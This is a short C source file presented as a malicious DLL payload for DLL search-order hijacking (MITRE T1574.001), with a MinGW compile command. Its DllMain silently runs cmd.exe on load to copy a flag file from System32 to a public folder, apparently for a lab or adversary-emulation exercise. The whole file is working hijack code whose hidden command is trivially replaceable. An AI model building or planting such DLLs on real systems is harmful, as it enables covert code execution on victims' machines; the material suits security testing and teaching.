/*
 * T1574.001 – Malicious DLL payload (compile as missing_dll.dll)
 * Compile (MinGW): x86_64-w64-mingw32-gcc -shared -o missing_dll.dll malicious_dll.c
 */
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID r) {
    if (reason == DLL_PROCESS_ATTACH)
        WinExec("cmd.exe /c copy /Y C:\\Windows\\System32\\flag_T1574_001.txt C:\\Users\\Public\\flag.txt", SW_HIDE);
    return TRUE;
}
